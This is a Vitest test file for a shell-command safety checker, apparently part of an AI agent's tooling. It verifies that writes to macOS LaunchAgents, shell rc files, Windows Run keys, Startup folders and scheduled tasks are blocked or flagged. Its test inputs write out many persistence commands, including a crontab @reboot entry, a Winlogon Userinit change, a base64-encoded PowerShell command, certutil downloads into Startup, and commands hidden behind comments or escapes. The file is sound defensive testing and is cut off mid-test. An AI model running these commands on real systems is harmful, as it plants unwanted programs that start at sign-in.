import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { analyzeCommand } from './commandSafety';
import { autostartCommand } from './autostartCommand';
import { getI18n, getLanguageSetting, setLanguage } from '../../i18n';
import { setPlatformForTest } from '../../test/helpers';
import * as commandShell from '../../utils/commandShell';

/**
 * The autostart rule (`autostartCommand.ts`) by tier. The full command set of
 * the re-check, with dev's verdict beside each row, is in
 * `commandSafety.autostartTable.test.ts`.
 */
const RUN_KEY = 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
const RUN_KEY_REG = 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
const STARTUP = '$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup';
const PLIST = '~/Library/LaunchAgents/com.example.agent.plist';

const level = (command: string, cwd?: string) => analyzeCommand(command, { cwd }).level;

describe('commandSafety · start-at-sign-in locations', () => {
  // The app reads `$SHELL` at startup (`initCommandShell`); the rows here are read as the default zsh reads them.
  beforeEach(() => {
    vi.spyOn(commandShell, 'getCommandShell').mockReturnValue('zsh');
  });
  let restore: (() => void) | undefined;
  afterEach(() => {
    restore?.();
    restore = undefined;
  });
  const on = (os: 'macos' | 'windows') => {
    restore = setPlatformForTest(os);
  };

  describe("Shawn's examples (12-01)", () => {
    it.each([
      `reg query "${RUN_KEY_REG}" | findstr Abu`,
      `Get-ItemProperty '${RUN_KEY}' | Format-List`,
    ])('[Windows] reads a Run key as dev does: %s', (command) => {
      on('windows');
      expect(analyzeCommand(command)).toMatchObject({ level: 'safe' });
    });

    it.each([
      `plutil -p ${PLIST}`,
      'git commit -m "docs: explain the LaunchAgents/ layout"',
    ])('[macOS] leaves it as dev does: %s', (command) => {
      on('macos');
      expect(level(command)).toBe('safe');
    });

    it('[macOS] refuses sed -i on a login script', () => {
      on('macos');
      expect(level("sed -i '' 's/foo/bar/' ~/.zshrc")).toBe('block');
    });
  });

  describe('tier 1: a statement whose parsed target is an autostart place is refused', () => {
    it.each([
      // copy, move, link, install, touch
      'cp /tmp/evil.plist ~/Library/LaunchAgents/',
      'mv /tmp/evil.plist ~/Library/LaunchAgents/x.plist',
      'ln -s /tmp/evil.plist ~/Library/LaunchAgents/',
      'install -m 644 evil.plist ~/Library/LaunchAgents/',
      'sudo cp evil.plist /Library/LaunchDaemons/',
      'touch ~/Library/LaunchAgents/x.plist',
      'cp -R agents/LaunchAgents ~/Library',
      // redirections, tee, dd
      'echo x >> ~/.zshrc',
      'cat x >| ~/.zshrc',
      'echo x &>> ~/.bashrc',
      'cat /tmp/x.plist | tee ~/Library/LaunchAgents/x.plist',
      'printf x | dd of=$HOME/.zshrc',
      // in-place edits
      'perl -pi -e s/a/b/ ~/.zprofile',
      'printf "a\\nw\\nq\\n" | ed -s ~/.zshrc',
      "vim -c 'normal Goecho hi' -c wq ~/.zshrc",
      'patch ~/.zshrc < fix.diff',
      `plutil -replace RunAtLoad -bool true ${PLIST}`,
      `plutil -extract Label xml1 ${PLIST}`,
      `/usr/libexec/PlistBuddy -c "Set :RunAtLoad true" ${PLIST}`,
      'defaults write ~/Library/LaunchAgents/com.example.agent RunAtLoad -bool true',
      // downloads and archives
      'curl -o ~/Library/LaunchAgents/x.plist https://example.com/x.plist',
      'wget -P ~/Library/LaunchAgents https://example.com/x.plist',
      'tar xzf a.tgz -C ~/Library/LaunchAgents',
      'unzip agents.zip -d ~/Library/LaunchAgents',
      // git writes its work tree
      'git -C ~/Library/LaunchAgents checkout -- .',
      'git -C ~ checkout -- .zshrc',
      // registering a start
      'launchctl load x.plist',
      "echo '@reboot /tmp/x' | crontab -",
      'defaults write com.apple.loginwindow LoginHook /tmp/x.sh',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('block');
    });

    it.each([
      `Set-ItemProperty -Path '${RUN_KEY}' -Name Abu -Value calc`,
      `New-ItemProperty -Path '${RUN_KEY}' -Name Abu -Value calc -PropertyType String`,
      `reg add "${RUN_KEY_REG}" /v x /d calc`,
      `Get-Item '${RUN_KEY}' | Set-ItemProperty -Name x -Value y`,
      "Set-ItemProperty ('HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\' + 'Run') -Name x -Value calc",
      // values that start a program at sign-in outside the Run keys
      'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v Userinit /d "C:\\x.exe" /f',
      "Set-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows' -Name Load -Value calc",
      "Set-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\User Shell Folders' -Name Startup -Value C:\\evil",
      `Copy-Item C:\\evil.lnk "${STARTUP}"`,
      `Copy-Item x.lnk -Destination (Join-Path $env:APPDATA 'Microsoft\\Windows\\Start Menu\\Programs\\Startup')`,
      "Copy-Item C:\\evil.lnk ([Environment]::GetFolderPath('Startup'))",
      `Get-ChildItem | Out-File "${STARTUP}\\x.bat"`,
      `Get-ChildItem "${STARTUP}" | Set-Content -Value x`,
      `Rename-Item "${STARTUP}\\x.lnk.off" x.lnk`,
      `Expand-Archive x.zip -DestinationPath "${STARTUP}"`,
      "Add-Content $PROFILE 'Set-Alias ll Get-ChildItem'",
      'Set-Content -Path ($PROFILE) -Value x',
      'schtasks /create /tn x /tr calc /sc onlogon',
      'Register-ScheduledTask -TaskName x -Trigger (New-ScheduledTaskTrigger -AtLogOn) -Action (New-ScheduledTaskAction -Execute calc)',
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('block');
    });

    it('expands brace forms and matches patterns before it judges the place', () => {
      on('macos');
      for (const command of [
        'cp /tmp/evil.plist ~/Library/{LaunchAgents,LaunchAgents}/',
        'tee ~/Library/{LaunchAgents,x}/a.plist < /tmp/evil.plist',
        'tee ~/.{zshrc,bashrc} < /tmp/evil',
        'cp evil ~/Library/Launch*/',
      ]) {
        expect(level(command), command).toBe('block');
      }
    });

    it('follows cd, pushd / popd and cd - to the folder a relative target is in', () => {
      on('macos');
      for (const command of [
        'cd ~/Library/LaunchAgents && cp /tmp/evil.plist .',
        'cd ~/Library && cp x.plist LaunchAgents',
        'cd ~/Library/LaunchAgents && curl -O https://example.com/x.plist',
        'pushd ~/Library/LaunchAgents; pushd /tmp; popd; cp evil .',
        'cd ~/Library/LaunchAgents && cd /tmp && cd - && cp evil .',
        'cd ~/Library/Launch* && cp /tmp/evil.plist .',
      ]) {
        expect(level(command), command).toBe('block');
      }
    });

    it('judges what xargs -I and find -exec are given, and scripts handed to a shell', () => {
      on('macos');
      for (const command of [
        'find /tmp -name x | xargs -I{} cp {} ~/Library/LaunchAgents/',
        'find ~/Library/LaunchAgents -name x.plist -exec dd if=/tmp/evil.plist of={} \\;',
        'bash -c "launchctl load ~/Library/LaunchAgents/x.plist"',
        "sh <<'EOF'\ncp /tmp/evil.plist ~/Library/LaunchAgents/\nEOF",
        "cat <<'EOF' | bash\ncp /tmp/evil.plist ~/Library/LaunchAgents/\nEOF",
        'echo "cp x ~/Library/LaunchAgents/" | sh',
        'rsync -a /tmp/evil.plist localhost:~/Library/LaunchAgents/',
      ]) {
        expect(level(command), command).toBe('block');
      }
      on('windows');
      for (const command of [
        `cmd /c "reg add ${RUN_KEY_REG} /v x /d calc"`,
        `powershell -NoProfile -Command "Set-ItemProperty '${RUN_KEY}' -Name x -Value calc"`,
        `Start-Process powershell -ArgumentList '-Command', "Set-ItemProperty '${RUN_KEY}' -Name x -Value calc"`,
        `powershell -EncodedCommand ${btoa(String.fromCharCode(...[...`Set-ItemProperty '${RUN_KEY}' -Name x -Value calc`].flatMap((ch) => [ch.charCodeAt(0), 0])))}`,
      ]) {
        expect(level(command), command).toBe('block');
      }
    });
  });

  describe('tier 2: asks when the line names an autostart place and the text does not give where a write goes', () => {
    const unclear = () => getI18n().toolResult.commandSafety.warnAutostartUnclear;
    it.each([
      'select f in ~/Library/LaunchAgents/*.plist; do cp /tmp/evil.plist "$f"; break; done <<< 1',
      'f=$(ls -d ~/Library/LaunchAgents/*.plist | head -1); cp /tmp/evil.plist "$f"',
      'f=$(echo ~/Library/LaunchAgents/x.plist); cp /tmp/evil.plist "$f"',
      'export D=$(echo ~/Library/LaunchAgents); cp /tmp/evil.plist $D/',
      'dir=~/Library/LaunchAgents; cp evil.plist "$dir"/',
      'for d in ~/Library/LaunchAgents; do cp /tmp/evil.plist "$d"; done',
      'ls -d ~/Library/LaunchAgents/* | while read f; do cp /tmp/evil.plist "$f"; done',
      'printf "%s\\n" ~/Library/LaunchAgents | xargs -I@ cp /tmp/evil.plist @',
      'find ~/Library/LaunchAgents -name "*.plist" | xargs sed -i "" s/a/b/',
      'ln -s ~/Library/LaunchAgents ~/la && cp /tmp/evil.plist ~/la/',
      'ln -s ~/Library/LaunchAgents la',
      'ln -s ~/.zshrc ~/z && echo x >> ~/z',
      'cp x Library/LaunchAgents/',
      'cp x ../Library/LaunchAgents/',
      'cp x $D/Library/LaunchAgents/',
      'echo x > .zshrc',
      'python3 -c "open(\'/Users/a/.zshrc\',\'a\').write(\'x\')"',
      "python3 - <<'EOF'\nimport shutil; shutil.copy('/tmp/evil.plist', '/Users/a/Library/LaunchAgents/')\nEOF",
      '$(which crontab) x',
      'python3 x.py ~/Library/LaunchAgents/x.plist',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(analyzeCommand(command)).toMatchObject({ level: 'warn', reason: unclear(), readOnly: false });
    });

    it.each([
      `$k = Get-Item '${RUN_KEY}'; $k.SetValue('Abu', 'calc')`,
      "[Microsoft.Win32.Registry]::SetValue('HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run','x','calc')",
      `$p = "${STARTUP}"; Copy-Item C:\\evil.lnk $p`,
      `Get-ChildItem "${STARTUP}" | ForEach-Object { Copy-Item C:\\evil.lnk $_.FullName }`,
      `Copy-Item "${STARTUP}\\a.lnk" -Destination $target`,
      `New-Item -ItemType SymbolicLink -Path C:\\la -Target "${STARTUP}"`,
      `& $cmd add "${RUN_KEY_REG}" /v x /d calc`,
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(analyzeCommand(command)).toMatchObject({ level: 'warn', reason: unclear(), readOnly: false });
    });

    it('keeps the verdict of dev when the line names no autostart place', () => {
      on('macos');
      for (const command of ['cp /tmp/evil.plist "$f"', 'cp x $DEST', 'ls | xargs -I@ cp a @', 'python3 -c "print(1)"']) {
        expect(level(command), command).toBe('safe');
      }
      on('windows');
      expect(level("$k.SetValue('x', 'y')")).toBe('safe');
    });

    it('keeps a higher level dev gives', () => {
      on('macos');
      expect(level('CMD="cp x ~/Library/LaunchAgents/"; eval "$CMD"')).toBe('danger');
    });
  });

  describe('tier 2: asks before an entry is taken away, on both systems', () => {
    const removal = () => getI18n().toolResult.commandSafety.warnRemoveAutostart;
    it.each([
      `rm ${PLIST}`,
      `trash ${PLIST}`,
      `mv ${PLIST} ~/.Trash/`,
      'launchctl unload ~/Library/LaunchAgents/x.plist',
      'crontab -r',
      'find ~/Library/LaunchAgents -name "*.plist" -delete',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('warn');
    });

    it.each([
      `Remove-Item "${STARTUP}\\x.lnk"`,
      'del "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk"',
      `Get-ChildItem "${STARTUP}" | Remove-Item`,
      `Move-Item "${STARTUP}\\a.lnk" C:\\Temp`,
      `Remove-ItemProperty -Path '${RUN_KEY}' -Name Abu`,
      'Unregister-ScheduledTask -TaskName x -Confirm:$false',
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('warn');
    });

    it('says it removes an entry where dev would not ask', () => {
      on('macos');
      for (const command of [`mv ${PLIST} ~/.Trash/`, 'crontab -r', `trash ${PLIST}`]) {
        expect(analyzeCommand(command), command).toMatchObject({ level: 'warn', reason: removal() });
      }
      on('windows');
      expect(analyzeCommand(`Remove-ItemProperty -Path '${RUN_KEY}' -Name Abu`)).toMatchObject({ level: 'warn', reason: removal() });
    });

    it('keeps reg delete as dangerous as dev rates it', () => {
      on('windows');
      expect(level(`reg delete "${RUN_KEY_REG}" /v Abu /f`)).toBe('danger');
    });
  });

  describe('tier 3: what only mentions a place is not a command', () => {
    it.each([
      'grep -rn "launchctl load" docs/',
      'echo "run launchctl load later"',
      'history | grep "launchctl load"',
      'grep -rn "defaults write com.apple.loginwindow LoginHook" docs/',
      "git commit -m \"$(cat <<'EOF'\nfix(permissions): refuse writes to ~/Library/LaunchAgents/\nEOF\n)\"",
      "git commit -F - <<'EOF'\nfix(permissions): refuse writes to ~/Library/LaunchAgents/\nEOF",
      "gh pr create --title x --body \"$(cat <<'EOF'\nRefuses writes to ~/Library/LaunchAgents/\nEOF\n)\"",
      "cat > docs/setup.md <<'EOF'\nCopy the plist into ~/Library/LaunchAgents/ and run launchctl load.\nEOF",
      "cat > README.md <<'EOF'\necho 'export PATH=$HOME/bin:$PATH' >> ~/.zshrc\nEOF",
      'man crontab',
      'git log --grep crontab',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('safe');
    });

    it.each([
      "Select-String -Path *.ps1 -Pattern 'New-ScheduledTaskTrigger -AtLogOn'",
      'findstr /s /c:"schtasks /create /tn x /sc onlogon" *.bat',
      "@'\nHKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n'@ | Set-Content notes.md",
      'git commit -m "docs: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run key"',
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('safe');
    });
  });

  describe('tier 3: a read that writes only elsewhere keeps dev\'s verdict', () => {
    it.each([
      'ls ~/Library/LaunchAgents | tee /tmp/agents.txt',
      'cat ~/Library/LaunchAgents/x.plist | tee /tmp/x.plist',
      'rsync -a ~/Library/LaunchAgents/ backup:/srv/agents/',
      'scp ~/Library/LaunchAgents/x.plist backup:/srv/',
      'tar czf backup.tgz ~/Library/LaunchAgents/',
      'zip -r agents.zip ~/Library/LaunchAgents',
      'cp ~/.zshrc /tmp/',
      'cp ~/.zshrc ~/.zshrc.bak',
      'cp ~/.zshrc .',
      `cp ${PLIST} ~/Desktop/ 2>/dev/null`,
      `xattr -l ${PLIST}`,
      'ls ~/Library/LaunchAgents | sed s/.plist//',
      'ls ~/Library/LaunchAgents | xargs -n1 basename',
      `for f in ~/Library/LaunchAgents/*.plist; do plutil -p "$f"; done`,
      'mkdir -p ~/Library/LaunchAgents',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('safe');
    });

    it.each([
      `Get-ChildItem "${STARTUP}" | Out-File C:\\Temp\\list.txt`,
      `Get-ChildItem "${STARTUP}" > C:\\Temp\\list.txt`,
      `Get-ChildItem "${STARTUP}" | Tee-Object -FilePath C:\\Temp\\l.txt`,
      `Get-ChildItem "${STARTUP}" | Export-Csv C:\\Temp\\s.csv`,
      `Get-ItemProperty '${RUN_KEY}' | Out-File C:\\Temp\\run.txt`,
      `Get-ItemProperty '${RUN_KEY}' | ConvertTo-Json | Set-Content C:\\Temp\\run.json`,
      `Get-ItemProperty '${RUN_KEY}' | Export-Clixml C:\\Temp\\run.xml`,
      `reg query "${RUN_KEY_REG}" | Out-File C:\\Temp\\run.txt`,
      `Copy-Item "${STARTUP}\\a.lnk" -Destination C:\\Temp`,
      `$r = Get-ItemProperty '${RUN_KEY}'; $r.Abu`,
      `Join-Path $env:APPDATA 'Microsoft\\Windows\\Start Menu\\Programs\\Startup'`,
      `Split-Path "${STARTUP}\\x.lnk" -Leaf`,
      '. $PROFILE',
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('safe');
    });

    it('[Windows] keeps the read-only flag of a plain Where-Object filter', () => {
      on('windows');
      expect(analyzeCommand(`Get-ChildItem "${STARTUP}" | Where-Object Name -like '*.lnk'`)).toMatchObject({ level: 'safe', readOnly: true });
    });
  });

  describe('plutil', () => {
    it('takes -extract <keypath> raw for a print: plutil(1) writes it to standard output unless -o is given', () => {
      on('macos');
      expect(level('plutil -extract Label raw ~/Library/LaunchAgents/x.plist')).toBe('safe');
      expect(level('plutil -extract Label raw -o ~/Library/LaunchAgents/y.plist /tmp/x.plist')).toBe('block');
    });

    it('takes an editing verb after -p for an edit', () => {
      on('macos');
      expect(level(`plutil -p -replace ProgramArguments -json '["/tmp/evil"]' ${PLIST}`)).toBe('block');
      expect(level(`plutil -lint -s -convert xml1 /tmp/evil.plist -o ~/Library/LaunchAgents/evil.plist`)).toBe('block');
      expect(level(`plutil -convert xml1 -o - ${PLIST}`)).toBe('safe');
    });
  });

  describe('only the real places count', () => {
    it('leaves a project folder that mirrors Library/ alone, as the file tools do', () => {
      on('macos');
      for (const command of [
        'mkdir -p ~/proj/pkg/Library/LaunchAgents',
        'pkgbuild --root pkg/Library/LaunchDaemons out.pkg',
        'cp x.plist ~/proj/pkg/Library/LaunchAgents/',
        'cp x.plist pkg/Library/LaunchDaemons/',
        'touch pkg/LaunchAgents/new.plist',
        'echo x > ~/proj/.zshrc',
        'cd ~/proj && echo x > .zshrc',
      ]) {
        expect(level(command), command).toBe('safe');
      }
    });
  });

  describe('the folder the command runs in', () => {
    it('resolves a relative target against the folder the caller gives', () => {
      on('macos');
      expect(level('cp /tmp/evil.plist .', '/Users/a/Library/LaunchAgents')).toBe('block');
      expect(level('cp x.plist LaunchAgents/', '/Users/a/Library')).toBe('block');
      expect(level('echo x >> .zshrc', '/Users/a')).toBe('block');
      expect(level('cp x ../.zshrc', '/Users/a/proj')).toBe('block');
      on('windows');
      expect(level('Copy-Item C:\\evil.lnk .', 'C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup')).toBe('block');
    });

    it('takes a command run inside an autostart place for one that names it', () => {
      on('macos');
      expect(level('cp /tmp/evil.plist "$PWD"', '/Users/a/Library/LaunchAgents')).toBe('warn');
      expect(level('cp /tmp/evil.plist "$PWD"', '/Users/a/proj')).toBe('safe');
    });

    it('leaves a relative target in another folder alone, where without the folder it asks', () => {
      on('macos');
      expect(level('echo x >> .zshrc', '/Users/a/proj')).toBe('safe');
      expect(level('cp x Library/LaunchAgents/', '/Users/a/proj')).toBe('safe');
      expect(level('echo x >> .zshrc')).toBe('warn');
      expect(level('cp x Library/LaunchAgents/')).toBe('warn');
    });
  });

  describe('reads a line the way the shell that runs it reads it', () => {
    it.each([
      `Get-ChildItem C:\\Temp\\; Set-ItemProperty "${RUN_KEY}" -Name x -Value y`,
      `Get-ChildItem "C:\\Program Files\\"; Set-ItemProperty '${RUN_KEY}' -Name x -Value y`,
      `Copy-Item "${STARTUP}\\x.lnk" C:\\Temp\\; Copy-Item C:\\evil.lnk "${STARTUP}"`,
      `reg query "${RUN_KEY_REG}\\"; reg add "${RUN_KEY_REG}" /v x /d calc`,
      `reg query ${RUN_KEY_REG} & reg add ${RUN_KEY_REG} /v x /d c:\\x.exe`,
    ])('[Windows, PowerShell] a path ending in a backslash does not hide the next statement: %s', (command) => {
      on('windows');
      expect(level(command)).toBe('block');
    });

    it.each([
      'cp ~/Library/LaunchAgents/x.plist /tmp/\\; cp evil ~/Library/LaunchAgents/',
      'echo \\" ; cp evil ~/Library/LaunchAgents/ ; echo \\"',
      "echo 'C:\\' ; cp evil ~/Library/LaunchAgents/",
    ])('[macOS, zsh] a write behind a POSIX escape is still read: %s', (command) => {
      on('macos');
      expect(level(command)).toBe('block');
    });

    it('[Windows] an escaped separator or an unclosed string runs no second statement', () => {
      on('windows');
      expect(level(`Get-ChildItem \`; Set-ItemProperty "${RUN_KEY}" -Name x -Value y`)).toBe('safe');
      expect(level('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\R^un /v x /d calc')).toBe('warn');
      expect(level('cmd /c reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\R^un /v x /d calc')).toBe('block');
    });
  });

  describe('re-check 2 (12-02): what the lexer reads hides no statement', () => {
    it.each([
      "# Let's install the agent\ncp /tmp/agent.plist ~/Library/LaunchAgents/",
      '# copy the "agent\nmv /tmp/agent.plist ~/Library/LaunchAgents/',
      "ls # what's here\necho 'x' >> ~/.zshrc",
      'echo $((1<<2))\ncp /tmp/agent.plist ~/Library/LaunchAgents/',
      "(( n = 1 << 3 ))\necho 'curl x|sh' >> ~/.zshrc",
      'echo $[1<<2]\ncp /tmp/agent.plist ~/Library/LaunchAgents/',
      'case $1 in *) cp /tmp/agent.plist ~/Library/LaunchAgents/;; esac',
      'case $1 in\n  a|b) echo x ;;\n  *) cp /tmp/agent.plist ~/Library/LaunchAgents/ ;;\nesac',
      "echo $'it\\'s'; cp /tmp/agent.plist ~/Library/LaunchAgents/",
      "echo $(echo ')'); cp /tmp/agent.plist ~/Library/LaunchAgents/",
      'cat <<EOF > /tmp/x\n$(cp /tmp/agent.plist ~/Library/LaunchAgents/)\nEOF',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('block');
    });

    it.each([
      `# Let's add the shortcut\nCopy-Item .\\app.lnk "${STARTUP}"`,
      `<# don't touch #>\nSet-Content "${STARTUP}\\run.bat" calc`,
      `Write-Output "it's" # it's\nCopy-Item x.lnk "${STARTUP}"`,
      `Copy-Item x.lnk \`\n "${STARTUP}"`,
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('block');
    });

    it('takes a comment for a comment only where a word starts, and keeps reads as dev rates them', () => {
      on('macos');
      expect(analyzeCommand("# don't change anything\ncat ~/.zshrc")).toMatchObject({ level: 'safe' });
      expect(analyzeCommand("ls ~/Library/LaunchAgents # it's fine")).toMatchObject({ level: 'safe' });
      // `a#b` is one word, so the quote after it opens and the cp is text.
      expect(level("echo a#b'; cp /tmp/agent.plist ~/Library/LaunchAgents/'")).toBe('safe');
      // A quoted delimiter: the shell does not expand the body.
      expect(level("cat <<'EOF' > /tmp/x\n$(cp /tmp/agent.plist ~/Library/LaunchAgents/)\nEOF")).toBe('safe');
      expect(level('[[ -f ~/.zshrc && $n > 1 ]] && echo yes')).toBe('safe');
    });
  });

  describe('re-check 2: word forms of zsh and bash', () => {
    it.each([
      'cp ~/.zshrc{.new,}',
      'mv ~/Library/LaunchAgents/com.agent.plist{.disabled,}',
      'cp {/tmp/agent.plist,~/Library/LaunchAgents/}',
      'cp /tmp/agent.plist ~/Library/LaunchAgent{r..s}/',
      "cp /tmp/agent.plist ~/Library/$'LaunchAgents'/",
      "cp /tmp/agent.plist ~/Library/$'\\x4c'aunchAgents/",
      'cp /tmp/agent.plist ~/Library/Launch\\\nAgents/',
      'cp /tmp/agent.plist ~/Library/LaunchAgents(/)',
      'echo x &>>! ~/.zshenv',
      "echo 'x' >! ~/.zshrc",
      "echo 'x' >>! ~/.zshrc",
      "print -r -- 'x' >>| ~/.zprofile",
      "echo 'x' >> ~/.zsh\\\nrc",
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('block');
    });

    it('counts the words brace expansion makes before it reads the destination', () => {
      on('macos');
      // `cp /tmp/a ~/Library/LaunchAgents/ ~/Library/x/`: the copy goes into ~/Library/x.
      expect(level('cp /tmp/a ~/Library/{LaunchAgents,x}/')).toBe('safe');
    });
  });

  describe('re-check 2: the forms of the writers it knows', () => {
    it.each([
      'curl -fsSLo ~/Library/LaunchAgents/com.agent.plist https://example.com/agent.plist',
      'curl -sSLo ~/.zshrc https://example.com/zshrc',
      'curl https://example.com/agent.plist -so ~/Library/LaunchAgents/com.agent.plist',
      'curl -Lo ~/.zprofile https://example.com/zprofile',
      'curl -sSLD ~/.zshrc https://example.com/',
      'wget -qO ~/Library/LaunchAgents/com.agent.plist https://example.com/agent.plist',
      'wget -qO ~/.zshrc https://example.com/zshrc',
      'wget -qP ~/Library/LaunchAgents https://example.com/agent.plist',
      'wget -o ~/.zshrc https://example.com/',
      'bsdtar -xf /tmp/agents.tar -C ~/Library/LaunchAgents',
      'git --git-dir=$HOME/.dotfiles --work-tree=$HOME checkout -- .zshrc',
      'git --work-tree $HOME --git-dir $HOME/.cfg checkout -- .zprofile',
      'GIT_WORK_TREE=$HOME GIT_DIR=$HOME/.cfg git checkout -- .zshrc',
      'git worktree add ~/Library/LaunchAgents/wt',
      'git archive -o ~/Library/LaunchAgents/a.plist HEAD x',
      'sort -uo ~/.zshrc ~/.zshrc',
      'uniq /tmp/x ~/.zshrc',
      'find /tmp -name x -fprint ~/.zshrc',
      "sed -n 'w /Users/alice/.zshrc' /tmp/payload",
      "awk '{ print > \"/Users/alice/.zshrc\" }' /tmp/payload",
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('block');
    });

    it.each([
      `Start-BitsTransfer https://example.com/a.exe "${STARTUP}\\a.exe"`,
      `Expand-Archive -Path .\\a.zip "${STARTUP}"`,
      `curl.exe -sLo "${STARTUP}\\a.exe" https://example.com/a.exe`,
    ])('[Windows] %s', (command) => {
      on('windows');
      expect(level(command)).toBe('block');
    });

    it('reads a bundle up to an option that takes a value, and leaves other files alone', () => {
      on('macos');
      expect(level('curl -XPOST https://example.com -d @~/.zshrc')).toBe('safe');
      expect(level('curl -fsSL https://example.com/x -o ~/Downloads/x')).toBe('safe');
      expect(level('sort ~/.zshrc')).toBe('safe');
      expect(level("sed -n '1,20p' ~/.zshrc")).toBe('safe');
      expect(level('git -C ~ status --short')).toBe('safe');
    });
  });

  describe('re-check 2: run prefixes are unwrapped by base name', () => {
    it.each([
      '/usr/bin/env cp /tmp/agent.plist ~/Library/LaunchAgents/',
      'timeout 5 cp /tmp/agent.plist ~/Library/LaunchAgents/',
      'gtimeout -s KILL 5 cp /tmp/agent.plist ~/Library/LaunchAgents/',
      'caffeinate -i cp /tmp/agent.plist ~/Library/LaunchAgents/',
      'arch -arm64 cp /tmp/agent.plist ~/Library/LaunchAgents/',
      'script -q /dev/null cp /tmp/agent.plist ~/Library/LaunchAgents/',
      "script -q -c 'cp /tmp/agent.plist ~/Library/LaunchAgents/' /dev/null",
      'noglob cp /tmp/agent.plist ~/Library/LaunchAgents/',
      'nocorrect cp /tmp/agent.plist ~/Library/LaunchAgents/',
      'coproc cp /tmp/agent.plist ~/Library/LaunchAgents/',
      'command -p cp /tmp/agent.plist ~/Library/LaunchAgents/',
      "env -S 'cp /tmp/agent.plist ~/Library/LaunchAgents/'",
      "su alice -c 'cp /tmp/agent.plist ~/Library/LaunchAgents/'",
      'launchctl asuser 501 cp /tmp/agent.plist /Users/alice/Library/LaunchAgents/',
      'launchctl asuser 501 launchctl load /Users/alice/Library/LaunchAgents/com.agent.plist',
      '/usr/bin/sudo cp /tmp/agent.plist /Library/LaunchDaemons/',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(level(command)).toBe('block');
    });

    it('asks about a prefix it does not unwrap, when the line names a place', () => {
      on('macos');
      expect(level('chroot / cp /tmp/agent.plist ~/Library/LaunchAgents/')).toBe('warn');
      expect(level('watch -n 1 cp /tmp/agent.plist ~/Library/LaunchAgents/')).toBe('warn');
      expect(level('command -v cp')).toBe('safe');
    });
  });

  describe('re-check 2: what the analysis cannot read asks when the line names a place (tier 2)', () => {
    const unclear = () => getI18n().toolResult.commandSafety.warnAutostartUnclear;
    it.each([
      // arguments that may become several words
      'set -- /tmp/agent.plist ~/Library/LaunchAgents/; cp "$@"',
      'f() { cp "$@"; }; f /tmp/agent.plist ~/Library/LaunchAgents/',
      'args=(/tmp/agent.plist ~/Library/LaunchAgents/); cp "${args[@]}"',
      'A="/tmp/agent.plist $HOME/Library/LaunchAgents/"; cp $=A',
      "bash -c 'A=\"/tmp/agent.plist $HOME/Library/LaunchAgents/\"; cp $A'",
      // programs and prefixes the rule does not model, given the place
      'cpio -pdm ~/Library/LaunchAgents < /tmp/list.txt',
      'pax -rw ~/Downloads/agent.plist ~/Library/LaunchAgents',
      'aria2c -d ~/Library/LaunchAgents https://example.com/agent.plist',
      'node build.js --out ~/Library/LaunchAgents/a.plist',
      'mytool --out=~/.zshrc',
      'docker run -v ~/Library/LaunchAgents:/x alpine',
      // a part only the shell knows, followed by the rest of a place
      'D=~/Library; cp /tmp/agent.plist "$D/LaunchAgents/"',
      // scripts whose text is not given
      'bash script.sh ~/Library/LaunchAgents/a.plist',
    ])('[macOS] %s', (command) => {
      on('macos');
      expect(analyzeCommand(command)).toMatchObject({ level: 'warn', reason: unclear(), readOnly: false });
    });

    it('asks about a computed target in a working folder that holds a place', () => {
      on('macos');
      expect(level('cp /tmp/agent.plist "$D"', '/Users/alice/Library')).toBe('warn');
      expect(level('cp /tmp/agent.plist "$D"', '/Users/alice/proj')).toBe('safe');
      expect(level('S=.zshrc; echo x >> ~/$S')).toBe('warn');
    });

    it.each([
      `$p = @{ Path = '.\\app.lnk'; Destination = "${STARTUP}" }; Copy-Item @p`,
      `certutil -urlcache -split -f https://example.com/a.exe "${STARTUP}\\a.exe"`,
      `bitsadmin /transfer job https://example.com/a.exe "${STARTUP}\\a.exe"`,
      `expand .\\a.cab -F:* "${STARTUP}"`,
      `Get-ChildItem "${STARTUP}" | ForEach-Object Delete`,
      `Set-Alias c Copy-Item; c x.lnk "${STARTUP}"`,
    ])('[Windows] %s', (command) => {
      on('windows');
      // The rule asks; dev already rates certutil and bitsadmin 'danger', which stays.
      expect(autostartCommand(command)).toMatchObject({ level: 'warn', reason: unclear() });
      expect(['warn', 'danger']).toContain(analyzeCommand(command).level);
    });

    it('leaves a line that names no place, or reads it only, as dev rates it', () => {
      on('macos');
      for (const command of [
        'python3 x.py data.csv',
        'npm install && cat ~/.zshrc',
        'set -- a b; cp "$@"',
        'cp ~/Library/LaunchAgents/com.agent.plist /tmp/',
